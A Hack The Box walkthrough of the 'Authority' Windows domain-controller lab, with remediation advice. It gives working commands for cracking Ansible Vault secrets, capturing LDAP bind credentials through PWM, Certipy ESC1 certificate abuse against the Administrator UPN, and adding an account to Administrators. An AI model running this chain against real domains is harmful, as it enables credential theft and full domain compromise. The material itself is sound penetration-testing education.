# Authority — Hack The Box Walkthrough

A walkthrough of the **Authority** machine on Hack The Box, covering Windows Active Directory reconnaissance, SMB share enumeration, Ansible Vault credential recovery, the PWM (Password Management) web application, LDAP credential capture, WinRM access, Active Directory Certificate Services (AD CS) enumeration, ESC1 certificate-template abuse, and privilege escalation to domain Administrator.

The initial Nmap scan identifies a Windows Server 2019 domain controller for `authority.htb`. SMB enumeration reveals a readable `Development` share containing an `Automation\Ansible\PWM` directory. The directory includes Ansible configuration, inventory, and playbook files. The `main.yml` file contains Ansible Vault-encrypted values for the PWM administrator and LDAP administrator credentials. The encrypted values use the same vault password, which can be recovered by converting the vault data to a John the Ripper-compatible format and auditing it offline. The recovered vault password is then used with `ansible-vault decrypt` to reveal the stored credentials.

The credentials recovered from the Ansible files do not directly provide WinRM access. The report returns to the PWM application on HTTPS port `8443`. By changing the LDAP connection profile to point to the attacking machine and testing the profile, the application initiates an LDAP bind to the listener. The captured bind reveals the `svc_ldap` credential. This account provides an Evil-WinRM session and access to the user flag.

For privilege escalation, Certipy identifies an enabled AD CS certificate template named `CorpVPN` with an ESC1-style misconfiguration: domain users can enrol and supply an alternative subject identity, and the template supports client authentication. The report creates a computer account through LDAPS, requests a certificate with the Administrator UPN, and attempts certificate authentication. The domain controller does not support PKINIT in this environment, so the PFX is instead used with Certipy's LDAP-shell authentication path. The LDAP shell adds `svc_ldap` to the Administrators group. A subsequent WinRM session confirms administrative access and retrieves the root flag.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable Hack The Box lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, credentials, hashes, certificates, and flags are lab-specific. Do not reuse lab credentials or publish recovered secrets. Some original screenshots display passwords and other sensitive values; those values are deliberately replaced with placeholders in this README.

## Machine Information

| Property | Details |
|---|---|
| Platform | Hack The Box |
| Machine | Authority |
| Difficulty | Medium |
| Operating System | Windows Server 2019 |
| Hostname | `AUTHORITY` |
| Domain | `authority.htb` |
| Target IP in report | `10.129.229.56` (HTB instance IP; changes per session) |
| Primary Services | DNS, HTTP, Kerberos, RPC, SMB, LDAP, LDAPS, WinRM, HTTPS |
| Web Application | PWM Password Self Service |
| Initial Enumeration | SMB share `Development` |
| Credential Discovery | Ansible Vault files in `Automation\Ansible\PWM` |
| Initial Access | LDAP bind credential capture through PWM configuration |
| Initial User | `authority\svc_ldap` |
| Privilege Escalation | AD CS ESC1 certificate-template abuse |
| Certificate Template | `CorpVPN` |
| Final Access | Administrator |

## Scope

The assessment covers network service discovery, SMB share enumeration, Ansible configuration review, Ansible Vault password auditing and decryption, PWM web application enumeration, LDAP profile configuration, LDAP bind credential capture, WinRM authentication, AD CS certificate-template enumeration, ESC1 misconfiguration analysis, computer-account creation over LDAPS, certificate enrolment, Certipy LDAP-shell authentication, privileged group membership modification, and final administrative access.

## Objectives

- Identify exposed services and the Windows domain.
- Enumerate SMB shares and locate the readable `Development` share.
- Inspect the `Automation\Ansible\PWM` directory.
- Retrieve Ansible inventory and playbook files.
- Convert Ansible Vault data for offline password auditing.
- Recover the Ansible Vault password and decrypt the stored values.
- Identify PWM and LDAP credentials without publishing them.
- Enumerate the PWM application on HTTPS port `8443`.
- Modify the LDAP profile to test an attacker-controlled LDAP endpoint.
- Capture the LDAP bind credential in the authorised lab.
- Validate the `svc_ldap` account and establish WinRM access.
- Enumerate AD CS certificate authorities and templates.
- Identify the vulnerable `CorpVPN` certificate template.
- Create a computer account using LDAPS.
- Request a certificate with the Administrator UPN.
- Use Certipy LDAP-shell authentication when PKINIT is unavailable.
- Add `svc_ldap` to the Administrators group.
- Verify administrative access and retrieve the root flag.

## Skills & Tools

`Nmap` · `SMBMap` · `smbclient` · `Ansible Vault` · `John the Ripper` · `PWM` · `LDAP` · `Netcat` · `CrackMapExec / NetExec` · `Evil-WinRM` · `Certipy` · `AD CS` · `ESC1` · `Impacket addcomputer` · `LDAPS` · `Certificate Authentication` · `LDAP Shell`

## Attack Path

```text
Nmap reconnaissance
        |
        v
SMB share enumeration
        |
        v
Readable Development share
        |
        v
Automation\Ansible\PWM
        |
        v
Retrieve main.yml and Ansible inventory
        |
        v
Convert Ansible Vault values for John
        |
        v
Recover common Ansible Vault password
        |
        v
Decrypt PWM and LDAP credentials
        |
        v
PWM web application on HTTPS/8443
        |
        v
Modify LDAP profile to attacker-controlled LDAP endpoint
        |
        v
Trigger LDAP profile test
        |
        v
Capture svc_ldap bind credentials
        |
        v
Evil-WinRM as authority\svc_ldap
        |
        v
Retrieve user.txt
        |
        v
Certipy AD CS enumeration
        |
        v
Identify CorpVPN ESC1 template
        |
        v
Create computer account over LDAPS
        |
        v
Request certificate with Administrator UPN
        |
        v
PKINIT unavailable; use Certipy LDAP shell
        |
        v
Add svc_ldap to Administrators
        |
        v
Evil-WinRM administrative access
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -p- -T4 -A <TARGET_IP>
```

The original scan identifies a Windows Server 2019 host with the domain `authority.htb`. The exposed services include DNS, HTTP, Kerberos, RPC, SMB, LDAP, LDAPS, WinRM, and HTTPS.

| Port | Service | Observation |
|---|---|---|
| 53 | DNS | Simple DNS Plus |
| 80 | HTTP | Microsoft IIS 10.0 |
| 88 | Kerberos | Microsoft Windows Kerberos |
| 135 | MSRPC | Microsoft Windows RPC |
| 139 | NetBIOS-SSN | Windows networking |
| 389 | LDAP | Active Directory LDAP |
| 445 | SMB | Microsoft file sharing |
| 464 | kpasswd5 | Kerberos password service |
| 593 | RPC over HTTP | Microsoft Windows RPC |
| 636 | LDAPS | LDAP over TLS |
| 3268 | Global Catalog LDAP | Active Directory Global Catalog |
| 3269 | Global Catalog LDAPS | Global Catalog over TLS |
| 5985 | WinRM | Microsoft HTTPAPI |
| 8443 | HTTPS | PWM Password Self Service |

The LDAP certificate information also identifies the domain controller as `authority.htb` and references the `authority.htb.corp` naming context in certificate SAN details.

![Authority walkthrough evidence 01 — Nmap scan](assets/authority-stage-01.png)

## SMB Enumeration and Ansible Vault

### 2. Enumerate SMB Shares

Use SMBMap to enumerate the target's SMB shares:

```bash
smbmap -H <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
```

The report identifies the following shares:

- `ADMIN$`
- `C$`
- `Department Shares`
- `Development`
- `IPC$`
- `NETLOGON`
- `SYSVOL`

The `Development` share is readable and becomes the initial source of configuration files.

![Authority walkthrough evidence 02 — SMB share enumeration](assets/authority-stage-02.png)

### 3. Browse the Development Share

Connect to the readable share:

```bash
smbclient //<TARGET_IP>/Development -U '<USERNAME>'
```

List the directory structure:

```text
ls
cd Automation
ls
cd Ansible
ls
```

The report identifies the Ansible directory and then locates the `PWM` subdirectory.

![Authority walkthrough evidence 03 — Development share and Ansible directory](assets/authority-stage-03.png)

### 4. Locate the PWM Ansible Files

Navigate into the PWM directory:

```text
cd PWM
ls
```

The directory contains configuration and automation files, including:

- `ansible.cfg`
- `ansible_inventory`
- `defaults`
- `handlers`
- `meta`
- `README.md`
- `tasks`
- `templates`

The `defaults` directory contains `main.yml`, which is downloaded for local inspection. The inventory file is also retrieved.

```text
cd defaults
get main.yml
cd ..
get ansible_inventory
```

![Authority walkthrough evidence 04 — PWM Ansible files](assets/authority-stage-04.png)

### 5. Inspect main.yml

The `main.yml` file contains Ansible Vault-encrypted values for the PWM administrator and LDAP administrator credentials. The report also identifies the LDAP URL and directory base.

The encrypted values use the Ansible Vault format and are protected by a vault password. The vault data should be treated as sensitive even though it is not directly readable.

```bash
cat main.yml
```

The key finding is that multiple secrets are protected using the same Ansible Vault password, so recovering that one password can expose several credentials.

![Authority walkthrough evidence 05 — Encrypted main.yml configuration](assets/authority-stage-05.png)

### 6. Convert Ansible Vault Data for Offline Auditing

Prepare the encrypted values for John the Ripper using the Ansible Vault conversion helper:

```bash
ansible2john main.yml > hashes.txt
```

If the helper is not available as a standalone command, use the corresponding `ansible2john.py` script from the John the Ripper Jumbo tools.

The report separates the encrypted values into individual hash files for auditing. The screenshots show that the vault entries use the Ansible Vault AES256 format.

![Authority walkthrough evidence 06 — Ansible Vault values](assets/authority-stage-06.png)

### 7. Prepare the Hash Files

The report stores the converted Ansible Vault values in separate files and combines them into a John-compatible input file:

```bash
cat hash1.txt hash2.txt hash3.txt > hashes.txt
```

Keep the hash files private because they contain encrypted credential material. The same vault password protects the entries, so one successful password recovery can unlock all of them.

![Authority walkthrough evidence 07 — Vault hash files](assets/authority-stage-07.png)

### 8. Audit the Ansible Vault Password

Use John the Ripper with a wordlist:

```bash
john hashes.txt --wordlist=<WORDLIST_PATH>
```

The report successfully recovers the common Ansible Vault password. The password is not reproduced in this README.

![Authority walkthrough evidence 08 — John the Ripper Ansible Vault audit](assets/authority-stage-08.png)

### 9. Decrypt the Vault Values

Use `ansible-vault decrypt` to decrypt each file. The tool prompts for the recovered vault password:

```bash
ansible-vault decrypt hash1.txt
ansible-vault decrypt hash2.txt
ansible-vault decrypt hash3.txt
```

The decrypted values reveal credentials associated with the PWM service and LDAP accounts. The report identifies a service account named `svc_pwm`, a PWM administrator credential, and an LDAP administrator credential.

The screenshots contain the plaintext values. They are intentionally omitted from this README; use protected local notes for the authorised lab.

![Authority walkthrough evidence 09 — Ansible Vault decryption](assets/authority-stage-09.png)

## PWM and LDAP Credential Capture

### 10. Access PWM on Port 8443

Return to the web application:

```text
https://authority.htb:8443/
```

The application is PWM, a Password Self Service and configuration management platform. The report opens its configuration interface using the recovered PWM configuration password.

![Authority walkthrough evidence 10 — PWM configuration login](assets/authority-stage-10.png)

### 11. Inspect the LDAP Connection Profile

Within the PWM configuration editor, navigate to the LDAP connection settings. The existing profile contains an LDAP URL and a proxy user associated with the `svc_ldap` service account.

The report modifies the LDAP URL to point to the attacker's listener. This is done in the isolated HTB lab to test whether the application sends its LDAP bind credentials to the configured endpoint.

![Authority walkthrough evidence 11 — PWM LDAP connection profile](assets/authority-stage-11.png)

### 12. Configure the LDAP Listener

Start a Netcat listener on the LDAP port used by the modified profile:

```bash
nc -nvlp 389
```

In the PWM configuration, set the LDAP URL to the attacking machine's lab VPN address and port. Then use the application's **Test LDAP Profile** function to trigger a connection.

The report captures the LDAP bind request at the listener. The captured data includes the service account identity and authentication material. Do not reuse the captured password outside the lab or publish it in the repository.

![Authority walkthrough evidence 12 — LDAP bind captured by Netcat](assets/authority-stage-12.png)

### 13. Validate the svc_ldap Credentials

Validate the captured credentials against the target's services:

```bash
nxc smb <TARGET_IP> -u 'svc_ldap' -p '<CAPTURED_PASSWORD>'
```

The report confirms that the credentials are valid for the domain. The same account is then tested against WinRM.

![Authority walkthrough evidence 13 — Credential validation](assets/authority-stage-13.png)

### 14. Establish an Evil-WinRM Session

Connect using the recovered `svc_ldap` credentials:

```bash
evil-winrm -i <TARGET_IP> -u 'svc_ldap' -p '<CAPTURED_PASSWORD>'
```

Verify the current account:

```powershell
whoami
```

The session runs as:

```text
authority\svc_ldap
```

![Authority walkthrough evidence 14 — Evil-WinRM as svc_ldap](assets/authority-stage-14.png)

### 15. Retrieve the User Flag

Navigate to the service account's Desktop:

```powershell
cd C:\Users\svc_ldap\Desktop
dir
type user.txt
```

The report confirms successful retrieval of the user flag. The flag value is not repeated in this README.

![Authority walkthrough evidence 15 — User flag](assets/authority-stage-15.png)

## AD CS Enumeration and ESC1

### 16. Enumerate Certificate Authorities and Templates

Use Certipy to enumerate the Active Directory Certificate Services environment:

```bash
certipy find \
  -u 'svc_ldap@authority.htb' \
  -p '<CAPTURED_PASSWORD>' \
  -target <TARGET_IP> \
  -text \
  -vulnerable
```

The report identifies the certificate authority `AUTHORITY-CA` and an enabled certificate template named `CorpVPN`.

The template is flagged as vulnerable to ESC1 because enrolment permissions and template settings allow an enrollee to supply an alternative subject identity while the template supports client authentication.

![Authority walkthrough evidence 16 — Certipy AD CS enumeration](assets/authority-stage-16.png)

### 17. Review the ESC1 Finding

The Certipy output identifies the relevant `CorpVPN` template properties:

- Enrolment is available to a broad group that includes domain computers.
- The enrollee can supply a subject identity.
- The template supports client authentication.
- The template is enabled on the `AUTHORITY-CA` certificate authority.

Together, these properties create an ESC1-style misconfiguration. An eligible enrollee can request a certificate that authenticates as another domain identity, including a privileged account.

![Authority walkthrough evidence 17 — CorpVPN ESC1 template details](assets/authority-stage-17.png)

### 18. Check Machine-Account Creation

The report checks the domain's machine-account quota and confirms that a new computer account can be created. This provides an eligible identity for certificate enrolment.

The screenshot shows the domain machine-account quota query. The next step creates a computer account over LDAPS.

![Authority walkthrough evidence 18 — Machine account quota check](assets/authority-stage-18.png)

### 19. Create a Computer Account over LDAPS

Use Impacket `addcomputer` with LDAPS to create a lab computer account:

```bash
impacket-addcomputer \
  -method LDAPS \
  -computer-name '<NEW_COMPUTER_NAME>' \
  -computer-pass '<NEW_COMPUTER_PASSWORD>' \
  -dc-ip <TARGET_IP> \
  'authority.htb/svc_ldap:<CAPTURED_PASSWORD>'
```

The report successfully creates the computer account. The new account is used to request a certificate from the vulnerable template.

![Authority walkthrough evidence 19 — Computer account creation](assets/authority-stage-19.png)

### 20. Request a Certificate with the Administrator UPN

Use Certipy to request a certificate from `AUTHORITY-CA` using the `CorpVPN` template and the Administrator UPN:

```bash
certipy req \
  -u '<NEW_COMPUTER_ACCOUNT>$' \
  -p '<NEW_COMPUTER_PASSWORD>' \
  -ca 'AUTHORITY-CA' \
  -dc-ip <TARGET_IP> \
  -template 'CorpVPN' \
  -upn 'administrator@authority.htb'
```

The report successfully requests a certificate and saves the certificate and private key in a PFX file.

![Authority walkthrough evidence 20 — Certificate request](assets/authority-stage-20.png)

### 21. Attempt Certificate Authentication

First, attempt to authenticate with the PFX using the normal Certipy authentication flow:

```bash
certipy auth -pfx administrator.pfx
```

The report shows that the domain controller does not support the PKINIT authentication path required by this operation. This is an environment limitation rather than evidence that the certificate request failed.

![Authority walkthrough evidence 21 — PKINIT authentication attempt](assets/authority-stage-21.png)

### 22. Use Certipy LDAP-Shell Authentication

The report instead authenticates to the domain controller over LDAPS using the certificate:

```bash
certipy auth \
  -pfx administrator.pfx \
  -ldap-shell \
  -dc-ip <TARGET_IP>
```

Certipy establishes an LDAP shell and authenticates the certificate identity as `authority\Administrator`. This provides an authenticated LDAP management context even though PKINIT is unavailable.

![Authority walkthrough evidence 22 — Certipy LDAP-shell authentication](assets/authority-stage-22.png)

### 23. Review LDAP-Shell Commands

At the LDAP shell, use the built-in help command to review supported operations:

```text
help
```

The report identifies the `add_user_to_group` operation, which can add a domain user to a specified group.

![Authority walkthrough evidence 23 — LDAP-shell help](assets/authority-stage-23.png)

### 24. Add svc_ldap to the Administrators Group

Use the LDAP shell to add the compromised service account to the local Administrators group:

```text
add_user_to_group svc_ldap administrators
```

The report confirms that the operation completes successfully.

This is the privilege-escalation step: the ESC1 certificate misconfiguration provides an Administrator-authenticated LDAP context, which is then used to modify group membership.

![Authority walkthrough evidence 24 — Add svc_ldap to Administrators](assets/authority-stage-24.png)

## Administrative Access

### 25. Establish the Final Evil-WinRM Session

Reconnect through WinRM using the `svc_ldap` credentials:

```bash
evil-winrm -i <TARGET_IP> -u 'svc_ldap' -p '<CAPTURED_PASSWORD>'
```

Because the account has now been added to the Administrators group, the resulting session has administrative access to the host.

![Authority walkthrough evidence 25 — Administrative group modification result](assets/authority-stage-25.png)

### 26. Retrieve the Root Flag

Navigate to the Administrator profile and Desktop:

```powershell
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

The final screenshot confirms the presence of `root.txt` and records successful retrieval of the root flag.

![Authority walkthrough evidence 26 — Administrator Desktop and root flag](assets/authority-stage-26.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Readable SMB `Development` share | High | Exposes internal automation and configuration files |
| Ansible Vault secrets stored in accessible files | High | Enables offline password auditing and recovery of protected service credentials |
| Reuse of one Ansible Vault password across multiple values | High | A single recovered vault password exposes several credentials |
| PWM configuration allows LDAP profile modification | High | Enables an attacker with configuration access to redirect LDAP authentication |
| LDAP bind credentials sent to an attacker-controlled endpoint | Critical | Exposes a reusable domain service-account credential |
| AD CS `CorpVPN` template vulnerable to ESC1 | Critical | Allows certificate enrolment with an alternative privileged identity |
| Certificate-authenticated LDAP management context | Critical | Enables privileged directory changes |
| `svc_ldap` added to Administrators | Critical | Grants administrative access to the Windows host |
| Administrator access and root flag retrieval | Critical | Demonstrates full host compromise |

## Remediation Recommendations

- Restrict SMB share access and remove unnecessary read permissions from `Development`.
- Do not store sensitive automation files in broadly readable shares.
- Protect Ansible Vault files and use a strong, unique vault password.
- Avoid reusing one vault password across unrelated secrets and environments.
- Rotate credentials recovered from Ansible Vault and remove obsolete secrets.
- Restrict access to PWM configuration management and protect its administrative credentials.
- Prevent untrusted users from changing LDAP connection profiles.
- Enforce LDAPS and validate LDAP server certificates to prevent credential disclosure to rogue endpoints.
- Use dedicated, least-privileged service accounts for LDAP proxy operations.
- Rotate the `svc_ldap` credential after exposure and review its group memberships.
- Audit AD CS templates for ESC1 conditions, especially enrollee-supplied subject names combined with client authentication.
- Remove the enrollee-supplies-subject setting unless it is explicitly required.
- Restrict certificate enrolment permissions to approved groups.
- Require manager approval or authorised signatures for sensitive certificate templates where appropriate.
- Review certificate issuance logs and revoke certificates issued through vulnerable templates.
- Restrict who can create computer accounts and review machine-account quota settings.
- Monitor changes to privileged group membership.
- Avoid granting service accounts membership in local Administrators.
- Apply least privilege and use dedicated administrative accounts for host management.

## References

- [Hack The Box — Authority](https://www.hackthebox.com/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [SMBMap](https://github.com/ShawnDEvans/smbmap)
- [Ansible Vault Documentation](https://docs.ansible.com/ansible/latest/vault_guide/index.html)
- [John the Ripper](https://www.openwall.com/john/)
- [PWM Password Self Service](https://github.com/pwm-project/pwm)
- [NetExec](https://github.com/Pennyw0rth/NetExec)
- [Evil-WinRM](https://github.com/Hackplayers/evil-winrm)
- [Certipy](https://github.com/ly4k/Certipy)
- [Impacket](https://github.com/fortra/impacket)
- [SpecterOps — Certified Pre-Owned / AD CS](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [MITRE ATT&CK — Steal or Forge Kerberos Tickets](https://attack.mitre.org/techniques/T1558/)

---

*All 26 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: Nmap scan; SMBMap share enumeration; Development share and Ansible directory; PWM Ansible file listing; encrypted main.yml; Ansible Vault values; separated hash files; John the Ripper result; Ansible Vault decryption; PWM configuration login; LDAP connection profile; Netcat LDAP bind capture; credential validation; Evil-WinRM as svc_ldap; user flag; Certipy AD CS enumeration; CorpVPN ESC1 template details; machine-account quota check; computer account creation; certificate request; PKINIT failure; Certipy LDAP-shell authentication; LDAP-shell help; add svc_ldap to Administrators; group modification confirmation; and Administrator Desktop/root flag. The original screenshots include secret values; those values are not copied into the README. Commands use placeholders for addresses and credentials. Verify tool syntax and the current HTB target IP before reproducing the lab.*
